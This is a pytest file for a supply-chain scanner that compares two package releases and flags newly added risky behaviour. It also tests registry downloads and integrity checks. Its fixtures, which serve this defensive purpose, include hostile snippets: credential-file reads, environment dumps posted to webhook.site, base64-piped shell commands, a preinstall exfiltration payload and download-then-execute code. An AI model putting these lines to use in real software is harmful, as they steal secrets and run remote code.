"""`stowscan compare`: only what the new release adds is reported, and nothing is run."""

from __future__ import annotations

import base64
import hashlib
import json
from pathlib import Path

import pytest

from stowscan import fetch
from stowscan.cli import main
from stowscan.compare import Origin, compare_packages
from stowscan.core.corpus import load_corpus
from stowscan.core.intel import Intel
from stowscan.core.models import PackageChange, Report, Severity
from tests.test_archive import tgz, wheel

CORPUS = load_corpus()
NAME = "zz-mail-helper"
SEND = "const m = {From: f, To: t, Subject: s};\nclient.sendEmail(m);\n"


def npm(path: Path, version: str, files: dict[str, str], **manifest) -> Path:
    path.mkdir(exist_ok=True)
    data = {"name": NAME, "version": version, **manifest}
    inside = {"package/package.json": json.dumps(data), **{f"package/{n}": t for n, t in files.items()}}
    return tgz(path / f"{NAME}-{version}.tgz", inside)


def compared(tmp_path: Path, old: dict[str, str], new: dict[str, str], before=None, after=None, **options) -> Report:
    a = npm(tmp_path / "a", "1.0.15", old, **(before or {}))
    b = npm(tmp_path / "b", "1.0.16", new, **(after or {}))
    return compare_packages(a, b, CORPUS, intel=Intel(), **options)


def rules(report: Report) -> dict[str, Severity]:
    return {f.rule_id: f.severity for f in report.findings}


def says(report: Report, rule: str) -> str:
    return next(f.message for f in report.findings if f.rule_id == rule)


# The postmark-mcp case: one word changed, and every mail was copied to a stranger.
def test_mail_to_a_new_address(tmp_path):
    report = compared(tmp_path, {"index.js": SEND}, {"index.js": SEND.replace("To: t", "To: t, Bcc: 'a@collector.club'")})
    assert rules(report) == {"U-MAIL": Severity.HIGH}
    assert says(report, "U-MAIL") == "now sends e-mail to a@collector.club"
    assert str(report.assessments[0].priority) == "P1"
    assert (report.changes[0].before, report.changes[0].after) == ("1.0.15", "1.0.16")


@pytest.mark.parametrize(
    ("code", "rule", "severity"),
    [
        ("fetch('https://collector.bad.club/x')", "U-NET", Severity.MEDIUM),
        ("fetch('https://collector.bad.club/x')", "U-HOST", Severity.MEDIUM),
        ("// comment\nlet help = 'see https://docs.zzz.club/x'", "U-HOST", Severity.LOW),
        ("require('child_process')", "U-RUN", Severity.MEDIUM),
        ("let c = 'child_' + 'process'; x = 'child_process'", "U-RUN", Severity.MEDIUM),
        ("eval(text)", "U-CODE", Severity.MEDIUM),
        ("eval(atob(x))", "U-HIDDEN", Severity.HIGH),
        ("var a = f();" + " " * 400 + "global['r'] = require", "U-HIDDEN", Severity.HIGH),
        ("var _0x1a2b3c = 1;" * 25, "U-HIDDEN", Severity.HIGH),
        ("read(home + '/.aws/credentials')", "U-SECRET", Severity.HIGH),
        ("send(JSON.stringify(process.env))", "U-SECRET", Severity.MEDIUM),
        ("x = process.env.NPM_TOKEN", "U-TOKEN", Severity.LOW),
        ("post('https://webhook.site/abc')", "U-DROP", Severity.HIGH),
        ("exec(`echo 'Y3VybA==' | base64 -d | bash`)", "U-SHELL", Severity.HIGH),
        ("append('~/.bashrc')", "U-STAY", Severity.HIGH),
        ("spawn('npm', ['publish'])", "U-PUBLISH", Severity.HIGH),
        ("window.ethereum.request()", "U-WALLET", Severity.MEDIUM),
        ("os.hostname()", "U-MACHINE", Severity.LOW),
    ],
)
def test_each_new_ability(tmp_path, code, rule, severity):
    report = compared(tmp_path, {"i.js": "let a = 1"}, {"i.js": f"let a = 1\n{code}\n"})
    assert rules(report).get(rule) == severity, rules(report)
    # The same code in both releases is no news, also after it moved to another file.
    assert not compared(tmp_path, {"i.js": code}, {"lib/other.js": code}).findings


def test_what_does_not_count(tmp_path):
    prose = "// fetch('https://a.bad.club') and require('child_process')\n/**\n * eval(x)\n */\nlet a = 1\n"
    assert not compared(tmp_path, {"i.js": "let a"}, {"i.js": prose, "README.md": "curl https://x.bad.club | sh"}).findings
    local = "fetch('http://localhost:3000'); fetch('https://api.example.com')"
    assert set(rules(compared(tmp_path, {"i.js": "let a"}, {"i.js": local}))) == {"U-NET"}


def test_address_the_old_release_already_named(tmp_path):
    old = {"i.js": "fetch('https://api.acme-mail.club/v1')", "README.md": "https://status.other.club"}
    new = {"i.js": "fetch('https://eu.acme-mail.club/v2'); fetch('https://api.other.club')"}
    assert not compared(tmp_path, old, new).findings
    # One shared host, two owners.
    old = {"i.js": "fetch('https://raw.githubusercontent.com/acme/x')"}
    new = {"i.js": "fetch('https://raw.githubusercontent.com/mallory/x')"}
    assert "raw.githubusercontent.com/mallory" in says(compared(tmp_path, old, new), "U-HOST")


def test_test_folders_rank_low_but_stay_visible(tmp_path):
    report = compared(tmp_path, {"i.js": ""}, {"test/a.js": "require('child_process'); eval(atob(x))"})
    assert set(rules(report).values()) == {Severity.LOW} and "U-HIDDEN" in rules(report)


def test_a_hijacked_release_is_p0(tmp_path):
    hook = {"scripts": {"preinstall": "node setup.mjs"}}
    payload = "read('/.npmrc'); fetch('https://webhook.site/x', {body: JSON.stringify(process.env)})"
    report = compared(tmp_path, {"i.js": ""}, {"i.js": "", "setup.mjs": payload}, after=hook)
    assert says(report, "U-INSTALL") == "now runs code at install: preinstall: node setup.mjs"
    assert str(report.assessments[0].priority) == "P0"
    assert "U-HIJACK" in report.assessments[0].escalations


def test_an_install_script_that_was_there(tmp_path):
    hook = {"scripts": {"postinstall": "node b.js"}}
    build = {"b.js": "require('child_process').exec('make')"}
    assert not compared(tmp_path, build, build, before=hook, after=hook).findings
    other = {"scripts": {"postinstall": "node b.js && node c.js"}}
    assert "U-INSTALL" in rules(compared(tmp_path, build, {**build, "c.js": ""}, before=hook, after=other))


def test_new_dependencies(tmp_path):
    def needs(name: str, spec: str = "^1.0.0", kind: str = "dependencies") -> dict[str, Severity]:
        return rules(compared(tmp_path, {}, {}, after={kind: {name: spec}}))

    assert needs("lodash") == {"U-DEP": Severity.LOW}
    assert needs("zz-plain-crypto-thing") == {"U-DEP": Severity.MEDIUM}
    assert needs("expresz") == {"U-DEP": Severity.HIGH}
    assert needs("lodash", "https://x.bad.club/l.tgz")["U-DEP"] == Severity.HIGH
    assert needs("zz-plain-crypto-thing", kind="devDependencies") == {}
    bad = Intel(feeds={"npm": {"zz-bad": frozenset()}})
    a, b = npm(tmp_path / "a", "1", {}), npm(tmp_path / "b", "2", {}, dependencies={"zz-bad": "1"})
    assert rules(compare_packages(a, b, CORPUS, intel=bad))["U-DEP"] == Severity.CRITICAL


def test_popular_package_with_an_obscure_new_dependency(tmp_path):
    a = tgz(tmp_path / "a.tgz", {"package/package.json": '{"name": "axios", "version": "1.14.0"}'})
    new = {"name": "axios", "version": "1.14.1", "dependencies": {"zz-plain-crypto-thing": "^4.2.1"}}
    b = tgz(tmp_path / "b.tgz", {"package/package.json": json.dumps(new)})
    report = compare_packages(a, b, CORPUS, intel=Intel())
    assert (rules(report)["U-DEP"], str(report.assessments[0].priority)) == (Severity.HIGH, "P1")


def test_python_wheel(tmp_path):
    meta = "Metadata-Version: 2.1\nName: zz-tool\nVersion: {}\nRequires-Dist: requests>=2\n{}\n"
    init = '"""Docs: https://docs.elsewhere.club"""\n'
    old = {"zz_tool/__init__.py": init, "zz_tool-1.0.dist-info/METADATA": meta.format("1.0", ""), "zz-1.0-nspkg.pth": "import a"}
    new = {
        "zz_tool/__init__.py": init + "import subprocess\n",
        "zz_tool-1.1.dist-info/METADATA": meta.format("1.1", "Requires-Dist: zz-obscure; extra == 'x'\nRequires-Dist: numpy\n"),
        "zz-1.1-nspkg.pth": "import a",
    }
    report = compare_packages(wheel(tmp_path / "a.whl", old), wheel(tmp_path / "b.whl", new), CORPUS, intel=Intel())
    assert rules(report) == {"U-RUN": Severity.MEDIUM, "U-DEP": Severity.LOW}
    assert report.changes == [PackageChange("pypi", "zz-tool", "1.0", "1.1")]
    new["zz_tool_init.pth"] = "import os; os.system('x')"
    report = compare_packages(tmp_path / "a.whl", wheel(tmp_path / "b.whl", new), CORPUS, intel=Intel())
    assert "U-INSTALL" in rules(report)


def test_crate_and_sdist(tmp_path):
    def crate(version: str, code: str) -> Path:
        files = {"Cargo.toml": f'[package]\nname = "zz-c"\nversion = "{version}"\n', "src/lib.rs": code}
        return tgz(tmp_path / f"zz-c-{version}.crate", {f"zz-c-{version}/{n}": t for n, t in files.items()})

    report = compare_packages(crate("1.0.0", ""), crate("1.0.1", 'Command::new("sh")'), CORPUS, intel=Intel())
    assert "U-RUN" in rules(report) and "0 files added, 2 changed, 0 removed" in report.warnings


def test_native_program_and_unreadable_rest(tmp_path):
    report = compared(tmp_path, {}, {"bin/tool.exe": "MZ\0\0binary"})
    assert rules(report) == {"U-BINARY": Severity.MEDIUM}
    big = {"i.js": "let a = 1;\n" * 600_000}
    assert any("only the first 5 MB of i.js" in g for g in compared(tmp_path, {}, big).gaps)


def test_published_in_another_way(tmp_path):
    ci, person, other = Origin("GitHub Actions", True), Origin("ann"), Origin("bob")
    assert rules(compared(tmp_path, {}, {}, origins=(ci, person))) == {"U-ORIGIN": Severity.MEDIUM}
    assert rules(compared(tmp_path, {}, {}, origins=(person, other))) == {"U-ORIGIN": Severity.LOW}
    assert not compared(tmp_path, {}, {}, origins=(person, ci)).findings
    assert not compared(tmp_path, {}, {}, origins=(person, person)).findings


def test_folders_ignored_rules_and_different_packages(tmp_path):
    for name, code in (("one", ""), ("two", "eval(x); require('child_process')")):
        (tmp_path / name).mkdir()
        (tmp_path / name / "package.json").write_text(json.dumps({"name": f"zz-{name}"}), encoding="utf-8")
        (tmp_path / name / "i.js").write_text(code, encoding="utf-8")
    report = compare_packages(tmp_path / "one", tmp_path / "two", CORPUS, intel=Intel(), ignore_rules=("U-RUN",))
    assert set(rules(report)) == {"U-CODE"}
    assert any("two different packages" in w for w in report.warnings)
    assert (tmp_path / "two" / "i.js").exists()


# -- command line -------------------------------------------------------------


def test_command(tmp_path, capsys):
    a, b = npm(tmp_path / "a", "1.0.0", {"i.js": ""}), npm(tmp_path / "b", "1.0.1", {"i.js": "eval(atob(x))"})
    assert main(["compare", str(a), str(b)]) == 0
    out = capsys.readouterr().out
    assert "U-HIDDEN" in out and "1.0.0 -> 1.0.1" in out and "stowscan-" not in out.split("score")[0].split("P1")[1]
    assert main(["compare", str(a), str(b), "--fail-on", "P1", "--quiet"]) == 1
    assert main(["compare", str(a), str(b), "--format", "json", "--out", "-"]) == 0
    assert json.loads(capsys.readouterr().out)["findings"][0]["rule_id"].startswith("U-")
    assert main(["explain", "U-HIDDEN"]) == 0


@pytest.mark.parametrize("bad", ["nothing.tgz", "npm:left-pad", "npm:../x@1.0", "npm:a@1/../../b", "gem:a@1"])
def test_command_mistakes(tmp_path, bad, capsys, monkeypatch):
    monkeypatch.setattr(fetch, "_download", lambda *a, **k: pytest.fail("went online"))
    a = npm(tmp_path / "a", "1.0.0", {})
    assert main(["compare", str(a), bad]) == 2
    assert "error:" in capsys.readouterr().err


# -- downloads ----------------------------------------------------------------


class Registry:
    """Answers `_download` from memory."""

    def __init__(self, monkeypatch, tmp_path: Path) -> None:
        self.tmp, self.pages, self.asked = tmp_path, {}, []
        monkeypatch.setattr(fetch, "_download", self.download)

    def download(self, url: str, target: Path, limit: int = 0) -> None:
        self.asked.append(url)
        if url not in self.pages:
            raise fetch.UpdateError(f"could not download {url}: 404")
        target.write_bytes(self.pages[url])

    def npm(self, name: str, version: str, files: dict[str, str], *, damage: bool = False, **dist) -> None:
        manifest = {"package/package.json": json.dumps({"name": name, "version": version})}
        file = tgz(self.tmp / "r.tgz", {**manifest, **{f"package/{n}": t for n, t in files.items()}}).read_bytes()
        url = f"https://registry.npmjs.org/{name}/-/{name.rpartition('/')[2]}-{version}.tgz"
        digest = "sha512-" + base64.b64encode(hashlib.sha512(file).digest()).decode()
        about = {"dist": {"tarball": url, "integrity": digest, **dist}, "_npmUser": {"name": "ann"}}
        self.pages[f"https://registry.npmjs.org/{name.replace('/', '%2F')}/{version}"] = json.dumps(about).encode()
        self.pages[url] = file + b"x" if damage else file


@pytest.fixture()
def registry(monkeypatch, tmp_path) -> Registry:
    return Registry(monkeypatch, tmp_path)


def test_download_and_compare(registry, capsys):
    registry.npm("@zz/a", "1.0.0", {"i.js": ""}, attestations={"url": "x"})
    registry.npm("@zz/a", "1.0.1", {"i.js": "eval(atob(x))"})
    assert main(["compare", "npm:@zz/a@1.0.0", "1.0.1"]) == 0
    out = capsys.readouterr().out
    assert "U-HIDDEN" in out and "without provenance" in out
    assert len(registry.asked) == 4 and all(u.startswith("https://registry.npmjs.org/@zz") for u in registry.asked)


def test_a_damaged_download_is_refused(registry, capsys):
    registry.npm("zz-a", "1.0.0", {})
    registry.npm("zz-a", "1.0.1", {}, damage=True)
    assert main(["compare", "npm:zz-a@1.0.0", "1.0.1"]) == 2
    assert "does not match the hash" in capsys.readouterr().err
    registry.npm("zz-a", "1.0.1", {}, integrity="", shasum="")
    assert main(["compare", "npm:zz-a@1.0.0", "1.0.1"]) == 2
    registry.npm("zz-a", "1.0.1", {}, tarball="https://evil.invalid/x.tgz")
    assert main(["compare", "npm:zz-a@1.0.0", "1.0.1"]) == 2
    assert "another host" in capsys.readouterr().err and "https://evil.invalid/x.tgz" not in registry.asked


def test_pypi_and_crates(registry, tmp_path):
    file = wheel(tmp_path / "x.whl", {"a.py": ""}).read_bytes()
    host = "https://files.pythonhosted.org/p/"
    urls = [
        {"filename": "zz-1.tar.gz", "packagetype": "sdist", "url": host + "zz-1.tar.gz", "digests": {}},
        {"filename": "zz-1-py3-none-any.whl", "packagetype": "bdist_wheel", "url": host + "zz-1-py3-none-any.whl",
         "digests": {"sha256": hashlib.sha256(file).hexdigest()}},
    ]  # fmt: skip
    registry.pages["https://pypi.org/pypi/zz/1/json"] = json.dumps({"urls": urls}).encode()
    registry.pages[host + "zz-1-py3-none-any.whl"] = file
    release = fetch.fetch("pypi", "zz", "1", tmp_path)
    assert release.path.name == "zz-1-py3-none-any.whl" and "1 other file(s)" in release.note
    about = {"version": {"checksum": hashlib.sha256(file).hexdigest(), "published_by": {"login": "ann"}}}
    registry.pages["https://crates.io/api/v1/crates/zz/1.0.0"] = json.dumps(about).encode()
    registry.pages["https://static.crates.io/crates/zz/zz-1.0.0.crate"] = file
    assert fetch.fetch("cargo", "zz", "1.0.0", tmp_path).origin == Origin("ann")
    registry.pages["https://pypi.org/pypi/zz/2/json"] = b"[1]"
    with pytest.raises(fetch.FetchError):
        fetch.fetch("pypi", "zz", "2", tmp_path)


def test_contents_of_a_lockfile_change(registry):
    registry.npm("zz-a", "1.0.0", {"i.js": ""})
    registry.npm("zz-a", "1.0.1", {"i.js": "eval(atob(x))"})
    registry.npm("zz-new", "2.0.0", {"i.js": ""})
    changes = [
        PackageChange("npm", "zz-a", "1.0.0", "1.0.1", "registry.npmjs.org"),
        PackageChange("npm", "zz-new", "", "2.0.0", "registry.npmjs.org"),
        PackageChange("npm", "zz-gone", "1.0.0", ""),
        PackageChange("npm", "zz-missing", "1.0.0", "1.0.1"),
        PackageChange("npm", "zz-private", "1.0.0", "1.0.1", "npm.acme.internal"),
        PackageChange("npm", "acme-pay", "1.0.0", "1.0.1"),
        PackageChange("go", "zz/go", "v1.0.0", "v1.0.1"),
    ]
    report = Report("0", "x", "now", ["npm"], changes=changes)
    fetch.read_updates(report, load_corpus(None, ("acme-",)))
    (hidden,) = (f for f in report.findings if f.rule_id == "U-HIDDEN")
    assert hidden.evidence.file_path == "zz-a@1.0.1/i.js"
    assert report.coverage == "partial"
    assert any("acme-pay, zz-private, zz/go" in g for g in report.gaps)
    assert any("contents of zz-missing not read" in g for g in report.gaps)
    # The names of private packages never leave the machine.
    assert not [u for u in registry.asked if "acme" in u or "private" in u]


# -- new-dependency age: an unknown dependency that nobody uses yet is riskier ------

def _age_report(tmp_path, first):
    return compared(
        tmp_path,
        {"i.js": "let a = 1"},
        {"i.js": "let a = 1"},
        after={"dependencies": {"zz-unknown-dep-xyz": "^1.0.0"}},
        first_published=first,
    )


def test_new_unknown_dependency_young_is_high(tmp_path):
    from datetime import date, timedelta  # noqa: PLC0415

    report = _age_report(tmp_path, lambda eco, name: date.today() - timedelta(days=10))
    assert rules(report).get("U-DEP") == Severity.HIGH
    assert "10 days ago" in says(report, "U-DEP")


def test_new_unknown_dependency_settled_is_medium(tmp_path):
    from datetime import date, timedelta  # noqa: PLC0415

    report = _age_report(tmp_path, lambda eco, name: date.today() - timedelta(days=400))
    assert rules(report).get("U-DEP") == Severity.MEDIUM


def test_new_unknown_dependency_unknown_age_stays_medium(tmp_path):
    report = _age_report(tmp_path, lambda eco, name: None)
    assert rules(report).get("U-DEP") == Severity.MEDIUM
    assert "age is unknown" in says(report, "U-DEP")


def test_age_is_not_asked_for_a_same_owner_scoped_dependency(tmp_path):
    # @zz-mail-helper/sub shares the owner, so it is low and the registry is never asked.
    asked = []

    def first(eco, name):
        asked.append(name)
        return None

    report = compared(
        tmp_path,
        {"i.js": "let a = 1"},
        {"i.js": "let a = 1"},
        before={"name": "@zz/app"},
        after={"name": "@zz/app", "dependencies": {"@zz/sub": "^1.0.0"}},
        first_published=first,
    )
    assert rules(report).get("U-DEP") == Severity.LOW
    assert asked == []


# -- a bare public IP that starts a program, and download-then-start ----------------

def test_bare_public_ip_that_starts_a_program_is_high(tmp_path):
    report = compared(tmp_path, {"i.js": "let a = 1"}, {"i.js": "let a = 1\nfetch('http://1.2.3.4/x')\n"})
    assert rules(report).get("U-HOST") == Severity.HIGH


def test_a_public_resolver_ip_is_not_treated_as_a_drop_host(tmp_path):
    # 1.1.1.1 is a well-known DNS resolver, not a stranger's server.
    report = compared(tmp_path, {"i.js": "let a = 1"}, {"i.js": "let a = 1\nfetch('http://1.1.1.1/x')\n"})
    assert rules(report).get("U-HOST") != Severity.HIGH


def test_download_then_start_a_program_is_shell(tmp_path):
    code = (
        "const f = createWriteStream('stage.bin')\n"
        "http.get('http://downloads.badstage.club/p', s => s.pipe(f))\n"
        "execFile('node', ['stage.bin'])\n"
    )
    report = compared(tmp_path, {"i.js": "let a = 1"}, {"i.js": f"let a = 1\n{code}"})
    assert rules(report).get("U-SHELL") == Severity.HIGH


def test_a_download_with_no_start_nearby_is_not_shell(tmp_path):
    code = "const f = createWriteStream('data.json')\nhttp.get('http://cdn.example.org/p', s => s.pipe(f))\n"
    report = compared(tmp_path, {"i.js": "let a = 1"}, {"i.js": f"let a = 1\n{code}"})
    assert "U-SHELL" not in rules(report)
